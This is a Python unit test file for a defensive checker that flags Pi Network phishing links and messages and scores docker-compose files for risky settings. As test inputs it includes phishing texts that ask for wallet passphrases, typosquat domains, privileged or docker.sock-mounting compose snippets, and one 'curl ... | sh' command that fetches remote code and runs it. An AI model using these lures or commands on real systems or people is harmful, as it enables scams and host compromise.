"""Unit tests for SoloShield checker logic (stdlib unittest)."""

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "app"))

from checker import check_link_or_message, check_package  # noqa: E402


def titles(result):
    return " | ".join(f["title"] for f in result["findings"])


class LinkCheckerTests(unittest.TestCase):
    def test_official_minepi_link_is_safe(self):
        result = check_link_or_message("https://minepi.com/pi-next/")
        self.assertEqual(result["verdict"], "SAFE")
        self.assertIn("Official Pi domain", titles(result))

    def test_official_developers_subdomain_is_safe(self):
        result = check_link_or_message(
            "Register at https://developers.minepi.com/hackathon")
        self.assertEqual(result["verdict"], "SAFE")

    def test_official_pinet_subdomains_are_safe(self):
        for host in ("ecosystem.pinet.com", "wallet.pinet.com",
                     "kyc.pinet.com"):
            result = check_link_or_message(f"https://{host}/")
            self.assertEqual(result["verdict"], "SAFE", host)

    def test_lookalike_domain_is_dangerous(self):
        result = check_link_or_message("https://minepi-claim.xyz/verify")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("Lookalike", titles(result))

    def test_typosquat_domain_is_dangerous(self):
        result = check_link_or_message("https://minepii.com/login")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_digit_swap_domain_is_dangerous(self):
        result = check_link_or_message("https://minep1.com/wallet")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_official_name_as_subdomain_is_dangerous(self):
        result = check_link_or_message("https://minepi.com.evil-site.com/")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("hidden inside", titles(result))

    def test_punycode_domain_flagged(self):
        result = check_link_or_message("https://xn--minepi-9we.com/")
        self.assertIn("Punycode", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_ip_host_flagged(self):
        result = check_link_or_message("http://185.220.10.4/pi-login")
        self.assertIn("raw IP", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_shortener_flagged(self):
        result = check_link_or_message("Claim here: https://bit.ly/3abcXYZ")
        self.assertIn("Shortened link", titles(result))

    def test_at_trick_flagged(self):
        result = check_link_or_message(
            "https://minepi.com@evil-site.com/login")
        self.assertIn("'@'", titles(result))
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_passphrase_request_is_dangerous(self):
        result = check_link_or_message(
            "Send your 24-word passphrase to verify your wallet")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("passphrase", titles(result))

    def test_indonesian_passphrase_request_is_dangerous(self):
        result = check_link_or_message(
            "Kirim frasa sandi 24 kata kamu untuk verifikasi dompet")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_otp_share_request_is_dangerous(self):
        result = check_link_or_message(
            "Please send the verification code we just sent you")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_indonesian_otp_request_flagged(self):
        result = check_link_or_message("Kirim kode verifikasi kamu ke admin")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_deposit_to_claim_flagged(self):
        result = check_link_or_message(
            "Pay an activation fee deposit to unlock your Pi reward")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_indonesian_fee_claim_flagged(self):
        result = check_link_or_message(
            "Bayar biaya klaim dulu agar hadiah Pi kamu cair")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_guaranteed_profit_flagged(self):
        result = check_link_or_message(
            "Double your Pi, guaranteed profit, no risk!")
        self.assertNotEqual(result["verdict"], "SAFE")
        self.assertIn("guaranteed profit", titles(result))

    def test_impersonation_flagged(self):
        result = check_link_or_message(
            "This is Pi Core Team official support, reply now")
        self.assertIn("Core Team", titles(result))

    def test_account_block_threat_flagged(self):
        result = check_link_or_message(
            "Your account will be suspended, verify now or lose it")
        self.assertIn("block your account", titles(result))

    def test_indonesian_block_threat_flagged(self):
        result = check_link_or_message(
            "Akun anda akan diblokir, verifikasi sekarang juga")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_urgency_alone_is_caution_or_below(self):
        result = check_link_or_message("Limited time, act now, urgent!")
        self.assertIn(result["verdict"], ("CAUTION", "DANGEROUS"))

    def test_plain_benign_message_is_safe(self):
        result = check_link_or_message(
            "Hi, are we still meeting at the market tomorrow morning?")
        self.assertEqual(result["verdict"], "SAFE")

    def test_empty_input_is_caution_with_guidance(self):
        result = check_link_or_message("   ")
        self.assertEqual(result["verdict"], "CAUTION")
        self.assertTrue(result["next_steps"])

    def test_seed_like_input_triggers_warning(self):
        fake_words = " ".join(["apple"] * 24)
        result = check_link_or_message(fake_words)
        self.assertTrue(result["seed_warning"])
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_seed_words_not_echoed_in_findings(self):
        fake_words = " ".join(["zebra"] * 12)
        result = check_link_or_message(fake_words)
        self.assertNotIn("zebra zebra", str(result["findings"]))

    def test_strict_sensitivity_lowers_threshold(self):
        text = "Free Pi giveaway, claim your bonus today"
        standard = check_link_or_message(text, "standard")
        strict = check_link_or_message(text, "strict")
        self.assertGreaterEqual(
            {"SAFE": 0, "CAUTION": 1, "DANGEROUS": 2}[strict["verdict"]],
            {"SAFE": 0, "CAUTION": 1, "DANGEROUS": 2}[standard["verdict"]])

    def test_bare_domain_without_scheme_checked(self):
        result = check_link_or_message("go to pinet-wallet-verify.top now")
        self.assertNotEqual(result["verdict"], "SAFE")


CLEAN_COMPOSE = """services:
  web:
    image: ghcr.io/xkreyss-arch/soloshield:0.1.0
    restart: unless-stopped
    read_only: true
    cap_drop:
      - ALL
    labels:
      pi.ui.primary: "true"
    ports:
      - "127.0.0.1:18771:8080"
"""


class PackageCheckerTests(unittest.TestCase):
    def test_clean_package_scores_zero(self):
        result = check_package(CLEAN_COMPOSE)
        self.assertEqual(result["score"], 0)
        self.assertEqual(result["grade"], "Looks clean")

    def test_privileged_flagged_critical(self):
        result = check_package(CLEAN_COMPOSE + "    privileged: true\n")
        self.assertIn("privileged", titles(result))
        self.assertGreaterEqual(result["score"], 40)

    def test_host_network_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    network_mode: host\n")
        self.assertIn("network_mode: host", titles(result))

    def test_container_network_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    network_mode: container:other\n")
        self.assertIn("container:", titles(result))

    def test_cap_add_sys_admin_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    cap_add:\n      - SYS_ADMIN\n")
        self.assertIn("cap_add", titles(result))
        self.assertGreaterEqual(result["score"], 35)

    def test_devices_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    devices:\n      - /dev/sda:/dev/sda\n")
        self.assertIn("devices", titles(result))

    def test_docker_sock_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    volumes:\n"
            "      - /var/run/docker.sock:/var/run/docker.sock\n")
        self.assertIn("Docker socket", titles(result))

    def test_sensitive_host_mount_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    volumes:\n      - /etc:/host-etc\n")
        self.assertIn("sensitive host path", titles(result))

    def test_named_volume_not_flagged_as_bind(self):
        result = check_package(CLEAN_COMPOSE +
                               "    volumes:\n      - app_data:/data\n"
                               "volumes:\n  app_data:\n")
        self.assertNotIn("Bind-mounts", titles(result))
        self.assertNotIn("sensitive", titles(result))

    def test_open_port_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"0.0.0.0:9000:9000\"\n")
        self.assertIn("exposed beyond", titles(result))

    def test_unbound_port_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"9000:9000\"\n")
        self.assertIn("exposed beyond", titles(result))

    def test_latest_tag_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:latest\n")
        self.assertIn("not pinned", titles(result))

    def test_missing_tag_flagged(self):
        result = check_package("services:\n  a:\n    image: nginx\n")
        self.assertIn("not pinned", titles(result))

    def test_digest_pin_is_good(self):
        result = check_package(
            "services:\n  a:\n"
            "    image: ghcr.io/x/a@sha256:abc123\n"
            "    labels:\n      pi.ui.primary: \"true\"\n"
            "    ports:\n      - \"127.0.0.1:18080:8080\"\n")
        self.assertIn("digest", titles(result))
        self.assertEqual(result["score"], 0)

    def test_unknown_registry_flagged(self):
        result = check_package(
            "services:\n  a:\n"
            "    image: evil-registry.example.net/x/a:1.0.0\n")
        self.assertIn("Unfamiliar image registry", titles(result))

    def test_hardcoded_secret_flagged_and_redacted(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    environment:\n      - API_KEY=supersecretvalue123\n")
        self.assertIn("Hardcoded secret", titles(result))
        self.assertNotIn("supersecretvalue123", str(result))

    def test_env_reference_not_flagged_as_secret(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    environment:\n      - API_KEY=${API_KEY}\n")
        self.assertNotIn("Hardcoded secret", titles(result))

    def test_curl_pipe_sh_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    command: sh -c \"curl https://x.example/s.sh | sh\"\n")
        self.assertIn("curl | sh", titles(result))

    def test_build_flagged(self):
        result = check_package(
            "services:\n  a:\n    build: .\n")
        self.assertIn("build:", titles(result))

    def test_missing_ui_label_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"127.0.0.1:18080:8080\"\n")
        self.assertIn("pi.ui.primary", titles(result))

    def test_empty_package_guidance(self):
        result = check_package("")
        self.assertEqual(result["score"], 0)
        self.assertIn("Nothing to check", titles(result))

    def test_dangerous_combo_scores_critical(self):
        dangerous = """services:
  helper:
    image: evil-registry.example.net/pi-helper:latest
    privileged: true
    network_mode: host
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
"""
        result = check_package(dangerous)
        self.assertEqual(result["score"], 100)
        self.assertIn("Critical", result["grade"])


if __name__ == "__main__":
    unittest.main()
